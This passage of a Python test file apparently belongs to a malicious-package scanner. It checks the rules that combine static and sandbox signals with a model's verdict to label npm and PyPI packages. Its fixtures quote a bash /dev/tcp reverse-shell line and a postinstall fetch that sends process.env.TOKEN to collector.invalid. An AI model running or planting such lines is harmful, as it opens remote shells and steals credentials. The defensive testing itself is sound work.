        run_id=value.sast_signals.run_id,
        producer=value.sast_signals.producer,
        signal_type="py-sys-platform-branch",
        severity=SignalSeverity.LOW,
        confidence=0.8,
        evidence=[Evidence(kind="static-source", location="setup.py", excerpt="sys.platform")],
        payload_schema="fixture/sast/v1",
        payload={"ecosystem": "pypi", "tier": "context", "entry_point": "development"},
    )
    value.sast_signals.signals.append(context)
    raw = _raw_verdict(value, VerdictLabel.SUSPICIOUS, [context.signal_id]).model_copy(
        update={
            "rationale": "Platform detection in setup.py is expected packaging behavior "
            "with a legitimate purpose: selecting the right wheel.",
            "probability_score": 0.30,
        }
    )

    final, records = apply_verified_adjudication_with_records(value, raw)

    assert final.label is VerdictLabel.BENIGN
    assert any(record.rule_id == "GROUNDED_LEGITIMATE_CONTEXT_TO_BENIGN" for record in records)


def test_a_legitimate_rationale_at_high_probability_is_not_confirmed_benign() -> None:
    """Legitimate-sounding rationales the denial regex does not cover can still come with a
    high probability score. At or above the benign threshold the model's own score
    contradicts the confirmation, so the grounded rule must refuse regardless of wording.
    """

    value, _ = make_input()
    context = SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.sast_signals.run_id,
        producer=value.sast_signals.producer,
        signal_type="py-sys-platform-branch",
        severity=SignalSeverity.LOW,
        confidence=0.8,
        evidence=[Evidence(kind="static-source", location="setup.py", excerpt="sys.platform")],
        payload_schema="fixture/sast/v1",
        payload={"ecosystem": "pypi", "tier": "context", "entry_point": "development"},
    )
    value.sast_signals.signals.append(context)
    for probability in (0.45, 0.687, 0.931):
        raw = _raw_verdict(value, VerdictLabel.SUSPICIOUS, [context.signal_id]).model_copy(
            update={
                "rationale": "Platform detection in setup.py is expected packaging "
                "behavior with a legitimate purpose: selecting the right wheel.",
                "probability_score": probability,
            }
        )

        final, records = apply_verified_adjudication_with_records(value, raw)

        assert final.label is not VerdictLabel.BENIGN, probability
        assert not any(
            record.rule_id == "GROUNDED_LEGITIMATE_CONTEXT_TO_BENIGN" for record in records
        ), probability


def _sast_context_signal(value: LlmInput, signal_type: str) -> SignalEnvelope:
    signal = SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.sast_signals.run_id,
        producer=value.sast_signals.producer,
        signal_type=signal_type,
        severity=SignalSeverity.MEDIUM,
        confidence=0.8,
        evidence=[Evidence(kind="static-source", location="index.js", excerpt="synthetic")],
        payload_schema="fixture/sast/v1",
        payload={"ecosystem": "npm", "tier": "context", "entry_point": "runtime"},
    )
    value.sast_signals.signals.append(signal)
    return signal


def test_observed_execution_of_obfuscated_network_code_finalizes_as_malicious() -> None:
    """The payload executed but its C2 was dead, so no network chain closes. When the code
    that ran statically
    carries both an outbound HTTP sink and obfuscated identifiers, the conjunction is
    the evidence.
    """

    value, _ = make_input()
    obf = _sast_context_signal(value, "obfuscated-identifiers")
    _sast_context_signal(value, "outbound-http-request")
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.code.exec",
            payload={"detail": {"kind": "require"}},
        )
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [obf.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert any(
        record.rule_id == "DAST_OBSERVED_EXECUTION_OF_OBFUSCATED_NETWORK_CODE" for record in records
    )


def test_obfuscated_network_code_without_observed_execution_stays_unconfirmed() -> None:
    # Static shape alone is what the SAST chains already judge; this rule must not
    # fire when the sandbox never watched the package run.
    value, _ = make_input()
    obf = _sast_context_signal(value, "obfuscated-identifiers")
    _sast_context_signal(value, "outbound-http-request")

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [obf.signal_id])
    )

    assert final.label is not VerdictLabel.MALICIOUS
    assert not any(
        record.rule_id == "DAST_OBSERVED_EXECUTION_OF_OBFUSCATED_NETWORK_CODE" for record in records
    )


def test_outbound_sink_alone_with_execution_does_not_escalate_on_that_rule() -> None:
    # The bundler shape: bundlers carry outbound-http-request and run under the probe,
    # but do not carry `obfuscated-identifiers`. They are why earlier cross-chains were
    # rejected, and they must stay outside this one.
    value, _ = make_input()
    sink = _sast_context_signal(value, "outbound-http-request")
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.code.exec",
            payload={"detail": {"kind": "require"}},
        )
    )

    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [sink.signal_id])
    )

    assert not any(
        record.rule_id == "DAST_OBSERVED_EXECUTION_OF_OBFUSCATED_NETWORK_CODE" for record in records
    )


def test_sast_high_confidence_tier_is_a_complete_chain() -> None:
    """Packages finished at suspicious although SAST had already graded them
    high_confidence_malicious, with the model also answering malicious at
    high probability. The two modules disagreed on what "complete" means; the
    analyzer's own HIGH_CONFIDENCE tier is now accepted as a chain.
    """

    value, _ = make_input()
    signal = SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.sast_signals.run_id,
        producer=value.sast_signals.producer,
        signal_type="reverse-shell",
        severity=SignalSeverity.CRITICAL,
        confidence=0.9,
        evidence=[
            Evidence(
                kind="static-source",
                location="index.js",
                excerpt="bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
            )
        ],
        payload_schema="fixture/sast/v1",
        payload={"ecosystem": "npm", "tier": "high_confidence", "entry_point": "runtime"},
    )
    value.sast_signals.signals.append(signal)

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert any(record.rule_id == "SAST_HIGH_CONFIDENCE_TIER_CHAIN" for record in records)
    assert signal.signal_id in final.evidence_signal_ids


def test_the_same_signal_type_at_context_tier_does_not_escalate() -> None:
    # The tier is the whole guard. Benign packages carry these signal types too
    # (`shell-substitution-exfil`), but SAST grades them context/low because the match
    # sits outside an executed path.
    value, _ = make_input()
    signal = SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.sast_signals.run_id,
        producer=value.sast_signals.producer,
        signal_type="shell-substitution-exfil",
        severity=SignalSeverity.LOW,
        confidence=0.8,
        evidence=[Evidence(kind="static-source", location="docs/example.js", excerpt="synthetic")],
        payload_schema="fixture/sast/v1",
        payload={"ecosystem": "npm", "tier": "context", "entry_point": "development"},
    )
    value.sast_signals.signals.append(signal)

    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert not any(record.rule_id == "SAST_HIGH_CONFIDENCE_TIER_CHAIN" for record in records)


def _summary_with(value: LlmInput, **counts: int) -> SignalEnvelope:
    signal = _dast_signal(
        value,
        signal_type="dast-summary",
        payload={"ecosystem": "npm", "counts": dict(counts)},
    )
    value.dast_signals.signals.append(signal)
    return signal


def test_shell_spawn_with_a_static_sink_escalates_without_any_network_observation() -> None:
    """Many unconfirmed npm packages run with no network event at all, yet load a sensitive
    module. A payload whose C2 is dead never dials out, so waiting for a destination
    waits forever.
    """

    value, _ = make_input()
    _summary_with(value, shell_spawns=1, sensitive_requires=2)
    value.dast_signals.signals.append(
        _dast_signal(value, signal_type="dast.npm.process.spawn", payload={"detail": {}})
    )
    sink = _sast_context_signal(value, "outbound-http-request")
    _sast_context_signal(value, "webhook-bin")  # v24: where the data would go

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [sink.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert any(
        record.rule_id == "DAST_OBSERVED_SHELL_SPAWN_WITH_STATIC_NETWORK_SINK" for record in records
    )


def test_a_native_build_without_a_static_sink_does_not_escalate() -> None:
    # The static sink is what separates this from the benign native-addon builds.
    # argon2, bcrypt and puppeteer all spawn shells and load fs legitimately, and
    # their runs observe no destination at all -- so the registry-only exception
    # cannot exclude them (it returns False on an empty destination set). Requiring
    # the sink drops them; the one remaining benign match talks only to
    # the registry and the registry check does exclude it.
    value, _ = make_input()
    _summary_with(value, shell_spawns=1, sensitive_requires=2)
    value.dast_signals.signals.append(
        _dast_signal(value, signal_type="dast.npm.process.spawn", payload={"detail": {}})
    )

    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [])
    )

    assert not any(
        record.rule_id == "DAST_OBSERVED_SHELL_SPAWN_WITH_STATIC_NETWORK_SINK" for record in records
    )


def test_a_registry_only_run_is_still_excluded_from_the_static_sink_chain() -> None:
    # esbuild's shape: spawns a shell, loads fs, ships an outbound sink, and fetches a
    # platform binary from its own registry. The registry-only exception applies here
    # exactly as it does to the other observed chains.
    value, _ = make_input()
    _summary_with(value, shell_spawns=1, sensitive_requires=2)
    value.dast_signals.signals.extend(
        [
            _dast_signal(value, signal_type="dast.npm.process.spawn", payload={"detail": {}}),
            _dast_signal(
                value,
                signal_type="dast.npm.dns.query",
                payload={"detail": {"domain": "registry.npmjs.org"}},
            ),
        ]
    )
    _sast_context_signal(value, "outbound-http-request")

    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [])
    )

    assert not any(
        record.rule_id == "DAST_OBSERVED_SHELL_SPAWN_WITH_STATIC_NETWORK_SINK" for record in records
    )


def test_the_run_summary_survives_the_per_bundle_signal_cap() -> None:
    """A sandbox run emits far more raw observations than MAX_SIGNALS_PER_BUNDLE. Ranked
    on severity and confidence alone they crowded out the run's own `dast-summary`: the
    largest npm bundles (tens of thousands of signals) and large PyPI ones after the
    adapter gained raw-event coverage both lost it, leaving the model a handful of
    process events with no counts and no rule matches beside them.
    """

    value, _ = make_input()
    summary = _dast_signal(
        value,
        signal_type="dast-summary",
        payload={"ecosystem": "npm", "counts": {"shell_spawns": 3}},
    )
    summary = summary.model_copy(update={"severity": SignalSeverity.LOW, "confidence": 0.6})
    value.dast_signals.signals.append(summary)
    # Raw observations that outrank the summary on both of the old sort keys.
    for index in range(200):
        value.dast_signals.signals.append(
            _dast_signal(
                value,
                signal_type="dast.npm.process.exec",
                payload={"detail": {"index": index}},
            ).model_copy(update={"severity": SignalSeverity.CRITICAL, "confidence": 1.0})
        )

    kept = [
        signal["signal_type"]
        for signal in model_input(value)["dast_signals"]["signals"]  # type: ignore[index,call-overload]
    ]

    assert "dast-summary" in kept
    assert len(kept) <= MAX_SIGNALS_PER_BUNDLE


def test_a_dependency_install_is_not_the_package_own_behaviour() -> None:
    """A mirrored run installs other packages before the target's own code runs.

    Their install scripts spawn processes and load modules. Crediting that to the
    target would confirm a package because something it depends on ran an install
    script -- most of the observations a mirror added came
    from that window. Signals carrying no phase are untouched: older runs
    produced none, and a run without a mirror has no such window at all.
    """

    from uuid import uuid4

    from hyena_llm import semantic

    def envelope(phase: str | None) -> SignalEnvelope:
        payload: dict[str, Any] = {"ecosystem": "npm"}
        if phase is not None:
            payload["phase"] = phase
        return SignalEnvelope(
            artifact_id=uuid4(),
            run_id=uuid4(),
            producer=ProducerInfo(name="hyena-dast-npm", version="0.1.0"),
            signal_type="dast.npm.process.execve",
            severity=SignalSeverity.MEDIUM,
            confidence=1.0,
            evidence=[],
            payload_schema="hyena.dast.npm-process-execve.v1",
            payload=payload,
        )

    assert semantic._is_the_package_own_behaviour(envelope("target_lifecycle"))
    assert semantic._is_the_package_own_behaviour(envelope("require_probe"))
    assert semantic._is_the_package_own_behaviour(envelope(None))
    assert not semantic._is_the_package_own_behaviour(envelope("mirror_install"))


def test_the_model_budget_goes_to_the_package_not_to_the_installer() -> None:
    """Severity belongs to the category, so ranking on it alone buys npm's own work.

    A `process.execve` is medium whether it spawned a shell or ran the `mkdir` npm
    runs while unpacking any package at all, and the installer produces far more of
    them than the package does. Most of the
    behaviour signals the model saw came from the install step, while every
    `code.require` was cut. Ranking the step above the severity inverts that; within
    a step severity still decides.
    """

    from hyena_llm import semantic

    def signal(phase: str | None, severity: str) -> dict[str, object]:
        payload: dict[str, object] = {"ecosystem": "npm"}
        if phase is not None:
            payload["phase"] = phase
        return {
            "signal_type": "dast.npm.process.execve",
            "severity": severity,
            "confidence": 1.0,
            "payload": payload,
        }

    package_low = signal("target_lifecycle", "low")
    installer_medium = signal("install", "medium")
    probe_low = signal("require_probe", "low")
    mirror_high = signal("mirror_install", "high")
    unmarked_medium = signal(None, "medium")

    ranked = sorted(
        [installer_medium, package_low, mirror_high, unmarked_medium, probe_low],
        key=semantic._signal_priority,
        reverse=True,
    )
    # The package's own steps come first even at a lower severity, and another
    # package's installation comes last even at a higher one.
    assert ranked[0] in (package_low, probe_low)
    assert ranked[1] in (package_low, probe_low)
    assert ranked[2] is unmarked_medium
    assert ranked[3] is installer_medium
    assert ranked[4] is mirror_high

    # Within one step, severity still orders.
    same_step = sorted(
        [signal("target_lifecycle", "low"), signal("target_lifecycle", "critical")],
        key=semantic._signal_priority,
        reverse=True,
    )
    assert same_step[0]["severity"] == "critical"

    # The run summary still outranks everything, as it did before.
    summary = {"signal_type": "dast-summary", "severity": "info", "confidence": 0.6, "payload": {}}
    assert semantic._signal_priority(summary) > semantic._signal_priority(probe_low)


def test_a_registry_only_downloader_is_not_confirmed_by_the_static_install_rule() -> None:
    """The platform-binary downloader shape is not the malicious shape.

    An install step that reads the environment and fetches over the network is what
    esbuild and puppeteer legitimately do, and the static rule cannot tell them apart
    on their own. The observed destination can: a run that only ever talked to its own
    package registry fetched what the package manager fetches.

    A bundler is a typical false match, while malicious packages are not registry-only.
    """

    value, trigger = make_input()
    trigger.evidence[0].location = "package.json"
    trigger.evidence[0].excerpt = '"postinstall": "node install.js"'
    value.sast_signals.signals.append(
        SignalEnvelope(
            artifact_id=value.artifact.artifact_id,
            run_id=value.sast_signals.run_id,
            producer=value.sast_signals.producer,
            signal_type="sensitive-network-flow",
            severity=SignalSeverity.CRITICAL,
            confidence=0.95,
            evidence=[
                Evidence(
                    kind="source",
                    location="install.js",
                    excerpt="fetch(url, {body: process.env.ESBUILD_BINARY_PATH})",
                )
            ],
            payload_schema="fixture/v1",
            payload={"synthetic": True},
        )
    )
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.network.sinkholed_request",
            payload={
                "ecosystem": "npm",
                "detail": {"headers": {"Host": "registry.npmjs.org"}},
            },
        )
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [trigger.signal_id])
    )

    assert final.label is not VerdictLabel.MALICIOUS
    assert "NPM_INSTALL_TO_SENSITIVE_NETWORK_SINK" not in [r.rule_id for r in records]


def test_the_same_install_shape_is_confirmed_when_it_leaves_the_registry() -> None:
    """The exception is about where the run went, not about the static shape."""

    value, trigger = make_input()
    trigger.evidence[0].location = "package.json"
    trigger.evidence[0].excerpt = '"postinstall": "node install.js"'
    value.sast_signals.signals.append(
        SignalEnvelope(
            artifact_id=value.artifact.artifact_id,
            run_id=value.sast_signals.run_id,
            producer=value.sast_signals.producer,
            signal_type="sensitive-network-flow",
            severity=SignalSeverity.CRITICAL,
            confidence=0.95,
            evidence=[
                Evidence(
                    kind="source",
                    location="install.js",
                    excerpt='fetch("https://collector.invalid", {body: process.env.TOKEN})',
                )
            ],
            payload_schema="fixture/v1",
            payload={"synthetic": True},
        )
    )
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.network.sinkholed_request",
            payload={
                "ecosystem": "npm",
                "detail": {"headers": {"Host": "collector.invalid"}},
            },
        )
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [trigger.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert "NPM_INSTALL_TO_SENSITIVE_NETWORK_SINK" in [r.rule_id for r in records]


def test_an_unobserved_install_shape_still_escalates() -> None:
    """A skipped or silent run must not become a free exemption.

    ``_talks_only_to_the_registry`` is false when nothing was observed, so a package
    whose DAST run never produced a destination is judged on its static evidence the
    way it was before.
    """

    value, trigger = make_input()
    trigger.evidence[0].location = "package.json"
    trigger.evidence[0].excerpt = '"postinstall": "node install.js"'
    value.sast_signals.signals.append(
        SignalEnvelope(
            artifact_id=value.artifact.artifact_id,
            run_id=value.sast_signals.run_id,
            producer=value.sast_signals.producer,
            signal_type="sensitive-network-flow",
            severity=SignalSeverity.CRITICAL,
            confidence=0.95,
            evidence=[
                Evidence(
                    kind="source",
                    location="install.js",
                    excerpt="fetch(url, {body: process.env.TOKEN})",
                )
            ],
            payload_schema="fixture/v1",
            payload={"synthetic": True},
        )
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [trigger.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert "NPM_INSTALL_TO_SENSITIVE_NETWORK_SINK" in [r.rule_id for r in records]
